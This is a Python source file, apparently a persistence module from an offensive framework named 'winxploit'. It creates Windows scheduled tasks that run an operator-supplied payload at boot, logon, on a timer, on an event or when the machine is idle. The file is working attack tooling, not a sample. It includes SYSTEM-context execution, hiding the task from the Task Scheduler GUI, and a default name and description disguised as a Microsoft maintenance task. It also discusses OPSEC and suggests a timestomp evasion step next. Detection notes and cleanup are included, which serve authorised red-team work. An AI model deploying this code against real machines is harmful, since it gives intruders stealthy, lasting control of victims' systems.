"""
winxploit.modules.persistence.scheduled_task - Scheduled Task Persistence
==========================================================================

Establishes persistence by creating a Windows Scheduled Task with a boot,
logon, daily, interval-based, event-based, or idle trigger.  The task
survives reboots and re-fires according to the configured trigger.

**Mechanism**: Uses ``schtasks.exe`` (or PowerShell ``Register-ScheduledTask``)
to create a new scheduled task.  Supports SYSTEM and user execution contexts
as well as a ``HIDDEN`` flag to suppress the task from the GUI.  Optionally
creates tasks via XML definition for maximum flexibility.

OPSEC considerations:
    - **MEDIUM**: Scheduled tasks are a well-known persistence mechanism.
      Task creation generates Event ID 4698 in the Security log and
      Sysmon Event ID 1 (process creation of ``schtasks.exe``).  Task
      deletion generates Event ID 4699.
    - The task XML definition is stored on disk at
      ``C:\\Windows\\System32\\Tasks\\<TaskName>``.
    - GUID-based task names reduce visual fingerprinting but the task XML
      is still inspectable.

Detection surface:
    - Security Event ID 4698 (A scheduled task was created)
    - Security Event ID 4699 (A scheduled task was deleted)
    - Sysmon Event ID 1  (schtasks.exe / powershell.exe process creation)
    - Task XML on disk in ``C:\\Windows\\System32\\Tasks\\``
    - ``schtasks /Query`` enumeration

Prerequisites:
    - For ``RUN_AS=system``: local Administrator access is required.
    - For ``RUN_AS=user``: any user-level session is sufficient.

MITRE ATT&CK: T1053.005 (Scheduled Task/Job: Scheduled Task)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import uuid
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_TASKS_DIR = r"C:\Windows\System32\Tasks"

# schtasks trigger schedule strings
_TRIGGER_MAP = {
    "boot": "ONSTART",
    "logon": "ONLOGON",
    "daily": "DAILY",
    "interval": "MINUTE",
    "onevent": "ONEVENT",
    "onidle": "ONIDLE",
}

# XML task template for XML-based creation (more flexible than schtasks CLI)
_XML_TASK_TEMPLATE = """\
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>{description}</Description>
    <URI>{task_name}</URI>
  </RegistrationInfo>
  <Triggers>
    {trigger_xml}
  </Triggers>
  <Principals>
    <Principal id="Author">
      <UserId>{run_user}</UserId>
      <LogonType>InteractiveToken</LogonType>
      <RunLevel>{run_level}</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <Enabled>true</Enabled>
    <Hidden>{hidden}</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>{command}</Command>
    </Exec>
  </Actions>
</Task>
"""

_TRIGGER_XML_LOGON = """\
    <LogonTrigger>
      <Enabled>true</Enabled>
    </LogonTrigger>"""

_TRIGGER_XML_BOOT = """\
    <BootTrigger>
      <Enabled>true</Enabled>
    </BootTrigger>"""

_TRIGGER_XML_DAILY = """\
    <CalendarTrigger>
      <StartBoundary>2020-01-01T00:00:00</StartBoundary>
      <Enabled>true</Enabled>
      <ScheduleByDay>
        <DaysInterval>1</DaysInterval>
      </ScheduleByDay>
    </CalendarTrigger>"""

_TRIGGER_XML_INTERVAL = """\
    <TimeTrigger>
      <StartBoundary>2020-01-01T00:00:00</StartBoundary>
      <Enabled>true</Enabled>
      <Repetition>
        <Interval>PT{minutes}M</Interval>
        <StopAtDurationEnd>false</StopAtDurationEnd>
      </Repetition>
    </TimeTrigger>"""

_TRIGGER_XML_ONEVENT = """\
    <EventTrigger>
      <Enabled>true</Enabled>
      <Subscription>{event_query}</Subscription>
    </EventTrigger>"""

_TRIGGER_XML_ONIDLE = """\
    <IdleTrigger>
      <Enabled>true</Enabled>
    </IdleTrigger>"""


class ScheduledTaskPersistence(BaseModule):
    """Establish persistence via a Windows Scheduled Task.

    Creates a scheduled task with a configurable trigger (boot, logon,
    daily, minute-interval, event-based, or idle) that executes a payload
    command.  The module supports running as SYSTEM or the current user and
    can optionally hide the task from the Task Scheduler GUI.

    Features:
        - GUID-based task naming for stealth (optional).
        - XML-based task creation for advanced trigger configuration.
        - ONEVENT trigger for event-log-based firing.
        - ONIDLE trigger for idle-based firing.

    Workflow:
        1. Validate options and check privileges.
        2. Sanitize all user-supplied inputs.
        3. Build the ``schtasks /Create`` command (or XML definition).
        4. Execute the creation command.
        5. Verify the task exists with ``schtasks /Query``.
        6. Optionally set the hidden attribute via XML modification.
        7. Record the artifact.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/scheduled_task"
    description = (
        "Create a persistent scheduled task that executes a payload on "
        "boot, logon, daily, at a fixed minute interval, on event, or on idle"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1053/005/",
        "https://docs.microsoft.com/en-us/windows/win32/taskschd/task-scheduler-start-page",
        "https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create",
    ]
    mitre_attack = ["T1053.005"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Scheduled task creation (Security Event ID 4698)",
        "Scheduled task deletion (Security Event ID 4699)",
        "Task XML file in C:\\Windows\\System32\\Tasks",
        "schtasks.exe process creation (Sysmon Event ID 1)",
        "Process creation at trigger time (Sysmon Event ID 1)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _task_created: bool
    _task_name: str

    def __init__(self) -> None:
        self._task_created = False
        self._task_name = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TASK_NAME",
            description=(
                "Name for the scheduled task (set to 'auto' for GUID-based name)"
            ),
            option_type=OptionType.STRING,
            required=True,
            default="\\Microsoft\\Windows\\Maintenance\\SystemHealthCheck",
        )
        self.register_option(
            name="TRIGGER",
            description="Task trigger type",
            option_type=OptionType.ENUM,
            required=True,
            default="logon",
            choices=["boot", "logon", "daily", "interval", "onevent", "onidle"],
        )
        self.register_option(
            name="COMMAND",
            description="Command / binary path to execute",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="INTERVAL",
            description="Repetition interval in minutes (used with 'interval' trigger)",
            option_type=OptionType.INTEGER,
            required=False,
            default=60,
        )
        self.register_option(
            name="EVENT_CHANNEL",
            description=(
                "Event log channel for ONEVENT trigger "
                "(e.g., 'Microsoft-Windows-Sysmon/Operational')"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="System",
        )
        self.register_option(
            name="EVENT_ID",
            description="Event ID to trigger on (used with ONEVENT trigger)",
            option_type=OptionType.INTEGER,
            required=False,
            default=7040,
        )
        self.register_option(
            name="RUN_AS",
            description="Execution context for the task",
            option_type=OptionType.ENUM,
            required=True,
            default="user",
            choices=["system", "user"],
        )
        self.register_option(
            name="HIDDEN",
            description="Hide the task from the Task Scheduler GUI",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="USE_XML",
            description=(
                "Create task via XML definition instead of schtasks CLI "
                "(more flexible, supports all trigger types)"
            ),
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for scheduled task persistence.

        Validates:
            1. Target is Windows.
            2. schtasks.exe is available.
            3. Sufficient privileges for the chosen RUN_AS context.
            4. Task name is not already taken.
        """
        task_name = self._resolve_task_name()
        run_as = str(self.get_option("RUN_AS")).lower()

        try:
            # Windows check
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            # schtasks availability
            stdout, _, rc = await self._exec(session, "where schtasks.exe")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="schtasks.exe not found on target"
                )

            # Privileges for SYSTEM context
            if run_as == "system":
                is_admin = await self._is_admin(session)
                if not is_admin:
                    return CheckResult.not_vulnerable(
                        details=(
                            "RUN_AS=system requires Administrator privileges "
                            "which are not available"
                        )
                    )

            # Task name collision check
            sanitized_name = sanitize_command_arg(task_name)
            stdout, _, rc = await self._exec(
                session,
                f'schtasks /Query /TN "{sanitized_name}" 2>nul',
            )
            if rc == 0 and task_name.split("\\")[-1].lower() in stdout.lower():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"Task '{task_name}' already exists -- will be "
                        "replaced with /F flag"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Scheduled task persistence available -- schtasks.exe "
                    f"present, task name '{task_name}' is free"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Create the scheduled task for persistence.

        Steps:
            1. Build the schtasks /Create command (or XML definition).
            2. Sanitize all inputs.
            3. Execute the creation.
            4. Verify the task was created.
            5. Apply the hidden attribute if requested.
            6. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Scheduled Task")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        task_name = self._resolve_task_name()
        trigger = str(self.get_option("TRIGGER")).lower()
        command = self.get_option("COMMAND")
        interval = self.get_option("INTERVAL") or 60
        run_as = str(self.get_option("RUN_AS")).lower()
        hidden = self.get_option("HIDDEN")
        use_xml = self.get_option("USE_XML")
        event_channel = self.get_option("EVENT_CHANNEL") or "System"
        event_id = self.get_option("EVENT_ID") or 7040

        # Sanitize user-supplied inputs
        try:
            task_name = sanitize_command_arg(task_name)
            command = sanitize_command_arg(command)
            if trigger == "onevent":
                event_channel = sanitize_command_arg(event_channel)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        self._task_name = task_name

        # Resolve the schedule keyword
        schedule = _TRIGGER_MAP.get(trigger, "ONLOGON")

        output_lines.append(f"[*] Task name  : {task_name}")
        output_lines.append(f"[*] Trigger    : {trigger} (schedule={schedule})")
        output_lines.append(f"[*] Command    : {command}")
        output_lines.append(f"[*] Run as     : {run_as}")
        output_lines.append(f"[*] Hidden     : {hidden}")
        output_lines.append(f"[*] Use XML    : {use_xml}")
        if trigger == "interval":
            output_lines.append(f"[*] Interval   : every {interval} minute(s)")
        elif trigger == "onevent":
            output_lines.append(f"[*] Event chan : {event_channel}")
            output_lines.append(f"[*] Event ID   : {event_id}")
        output_lines.append("")

        try:
            # Privilege check for SYSTEM
            if run_as == "system":
                output_lines.append(
                    "[*] Checking Administrator privileges for SYSTEM context ..."
                )
                is_admin = await self._is_admin(session)
                if not is_admin:
                    return ModuleResult.failure(
                        error="RUN_AS=system requires Administrator privileges",
                        output="\n".join(output_lines),
                    )
                output_lines.append("[+] Administrator privileges confirmed")
                output_lines.append("")

            if use_xml:
                # XML-based creation
                output_lines.append("[*] Building XML task definition ...")
                xml_content = self._build_xml_definition(
                    task_name, trigger, command, run_as, hidden,
                    interval, event_channel, event_id,
                )
                output_lines.append("[*] Creating task via XML import ...")

                # Write XML to temp file, import, then delete
                temp_xml = f"C:\\Windows\\Temp\\{uuid.uuid4().hex[:8]}.xml"
                ps_write = (
                    f"Set-Content -Path '{temp_xml}' -Value @'\n"
                    f"{xml_content}\n'@ -Encoding Unicode; "
                    f"Write-Output 'XML_WRITTEN'"
                )
                stdout, stderr, rc = await self._run_ps(session, ps_write)
                if "XML_WRITTEN" not in stdout:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"Failed to write task XML: {error_detail}",
                        output="\n".join(output_lines),
                    )

                import_cmd = (
                    f'schtasks /Create /TN "{task_name}" '
                    f'/XML "{temp_xml}" /F'
                )
                stdout, stderr, rc = await self._exec(session, import_cmd)

                # Clean up temp file
                await self._exec(session, f'del /f /q "{temp_xml}" 2>nul')

                if rc != 0:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"XML task import failed: {error_detail}",
                        output="\n".join(output_lines),
                    )

                self._task_created = True
                output_lines.append(
                    f"[+] Task '{task_name}' created via XML import"
                )
            else:
                # CLI-based creation
                output_lines.append("[*] Building schtasks creation command ...")
                schtasks_cmd = self._build_create_command(
                    task_name, schedule, command, run_as, interval, trigger,
                    event_channel, event_id,
                )
                output_lines.append(f"[*] Command: {schtasks_cmd}")
                output_lines.append("")

                # Execute creation
                output_lines.append("[*] Creating scheduled task ...")
                stdout, stderr, rc = await self._exec(session, schtasks_cmd)

                if rc != 0:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"Scheduled task creation failed: {error_detail}",
                        output="\n".join(output_lines),
                    )

                self._task_created = True
                output_lines.append(
                    f"[+] Task '{task_name}' created successfully"
                )

            # Track task XML artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SCHEDULED_TASK,
                    path=task_name,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'schtasks /Delete /TN "{task_name}" /F',
                    description=(
                        f"Scheduled task '{task_name}' with {trigger} trigger "
                        f"executing {command}"
                    ),
                )
            )
            output_lines.append("")

            # Verify task
            output_lines.append("[*] Verifying task creation ...")
            stdout, _, rc = await self._exec(
                session,
                f'schtasks /Query /TN "{task_name}" /V /FO LIST 2>nul',
            )
            if rc == 0 and stdout.strip():
                output_lines.append("[+] Task verified:")
                for line in stdout.strip().splitlines()[:15]:
                    line = line.strip()
                    if line:
                        output_lines.append(f"    {line}")
            else:
                output_lines.append(
                    "[!] Could not verify task (may still be created)"
                )
            output_lines.append("")

            # Apply hidden attribute via PowerShell if requested (non-XML mode)
            if hidden and not use_xml:
                output_lines.append("[*] Setting task hidden attribute ...")
                hide_result = await self._set_hidden(session, task_name)
                if hide_result:
                    output_lines.append(
                        "[+] Task hidden from Task Scheduler GUI"
                    )
                else:
                    output_lines.append(
                        "[!] Failed to set hidden attribute -- task is still "
                        "visible in the GUI"
                    )
                output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Task     : {task_name}")
            output_lines.append(f"    Trigger  : {trigger}")
            ctx = "NT AUTHORITY\\SYSTEM" if run_as == "system" else "Current User"
            output_lines.append(f"    Context  : {ctx}")
            cleanup_str = f'schtasks /Delete /TN "{task_name}" /F'
            output_lines.append(f"    Cleanup  : {cleanup_str}")
            output_lines.append("")
            output_lines.append("[*] Detection surface:")
            output_lines.append("    - Security Event ID 4698 (task created)")
            output_lines.append("    - Sysmon Event ID 1 (schtasks.exe process)")
            output_lines.append(
                "    - Task XML on disk at C:\\Windows\\System32\\Tasks\\"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Scheduled task persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "scheduled_task",
                "task_name": task_name,
                "trigger": trigger,
                "schedule": schedule,
                "command": command,
                "run_as": run_as,
                "hidden": hidden,
                "use_xml": use_xml,
                "interval_minutes": interval if trigger == "interval" else None,
                "event_channel": event_channel if trigger == "onevent" else None,
                "event_id": event_id if trigger == "onevent" else None,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1053.005"],
            next_recommended=[
                "persistence/registry_run",
                "persistence/wmi_event",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the scheduled task to undo persistence.

        Returns ``True`` if the task was successfully deleted.
        """
        if not self._task_created or not self._task_name:
            return True

        try:
            del_cmd = f'schtasks /Delete /TN "{self._task_name}" /F'
            stdout, stderr, rc = await self._exec(session, del_cmd)

            if rc == 0 or "success" in (stdout + stderr).lower():
                self._task_created = False
                return True

            # Verify deletion
            stdout, _, rc = await self._exec(
                session,
                f'schtasks /Query /TN "{self._task_name}" 2>nul',
            )
            if rc != 0:
                self._task_created = False
                return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    def _resolve_task_name(self) -> str:
        """Resolve the task name, generating a GUID-based name if 'auto'."""
        raw_name = self.get_option("TASK_NAME")
        if raw_name and str(raw_name).lower() == "auto":
            guid = uuid.uuid4().hex[:12].upper()
            return f"\\Microsoft\\Windows\\Maintenance\\{guid}"
        return raw_name

    def _build_create_command(
        self,
        task_name: str,
        schedule: str,
        command: str,
        run_as: str,
        interval: int,
        trigger: str,
        event_channel: str = "System",
        event_id: int = 7040,
    ) -> str:
        """Build the ``schtasks /Create`` command string."""
        parts = [
            "schtasks",
            "/Create",
            f'/TN "{task_name}"',
            f"/SC {schedule}",
            f'/TR "{command}"',
            "/F",  # Force overwrite
        ]

        # Trigger-specific arguments
        if trigger == "interval":
            parts.append(f"/MO {interval}")
        elif trigger == "daily":
            parts.append("/MO 1")
        elif trigger == "onevent":
            # ONEVENT requires an XPath event query
            event_xpath = (
                f"*[System[Provider[@Name='Microsoft-Windows-*'] "
                f"and EventID={event_id}]]"
            )
            parts.append(f'/EC "{event_channel}"')
            parts.append(f'/MO "{event_xpath}"')

        # Run level / user context
        if run_as == "system":
            parts.append('/RU "NT AUTHORITY\\SYSTEM"')
            parts.append("/RL HIGHEST")
        else:
            parts.append("/RL LIMITED")

        return " ".join(parts)

    def _build_xml_definition(
        self,
        task_name: str,
        trigger: str,
        command: str,
        run_as: str,
        hidden: bool,
        interval: int = 60,
        event_channel: str = "System",
        event_id: int = 7040,
    ) -> str:
        """Build an XML task definition for ``schtasks /Create /XML``."""
        # Select trigger XML
        if trigger == "boot":
            trigger_xml = _TRIGGER_XML_BOOT
        elif trigger == "logon":
            trigger_xml = _TRIGGER_XML_LOGON
        elif trigger == "daily":
            trigger_xml = _TRIGGER_XML_DAILY
        elif trigger == "interval":
            trigger_xml = _TRIGGER_XML_INTERVAL.format(minutes=interval)
        elif trigger == "onevent":
            event_query = (
                f"<QueryList><Query Id='0' Path='{event_channel}'>"
                f"<Select Path='{event_channel}'>"
                f"*[System[EventID={event_id}]]"
                f"</Select></Query></QueryList>"
            )
            trigger_xml = _TRIGGER_XML_ONEVENT.format(
                event_query=event_query
            )
        elif trigger == "onidle":
            trigger_xml = _TRIGGER_XML_ONIDLE
        else:
            trigger_xml = _TRIGGER_XML_LOGON

        run_user = (
            "S-1-5-18" if run_as == "system" else "S-1-5-32-545"
        )
        run_level = (
            "HighestAvailable" if run_as == "system" else "LeastPrivilege"
        )

        return _XML_TASK_TEMPLATE.format(
            task_name=task_name,
            description="System maintenance task",
            trigger_xml=trigger_xml,
            run_user=run_user,
            run_level=run_level,
            hidden="true" if hidden else "false",
            command=command,
        )

    async def _set_hidden(self, session: Any, task_name: str) -> bool:
        """Set the hidden attribute on a scheduled task via PowerShell.

        Modifies the task XML to include ``<Hidden>true</Hidden>``.
        """
        ps_cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$task = Get-ScheduledTask -TaskName '{task_name.split(chr(92))[-1]}' "
            f"-ErrorAction SilentlyContinue; "
            f"if ($task) {{ "
            f"$task.Settings.Hidden = $true; "
            f"Set-ScheduledTask -InputObject $task; "
            f"Write-Output 'HIDDEN_SET' "
            f"}} else {{ Write-Output 'TASK_NOT_FOUND' }}"
            f'"'
        )
        stdout, _, rc = await self._exec(session, ps_cmd)
        return rc == 0 and "HIDDEN_SET" in stdout

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script and return (stdout, stderr, rc)."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()
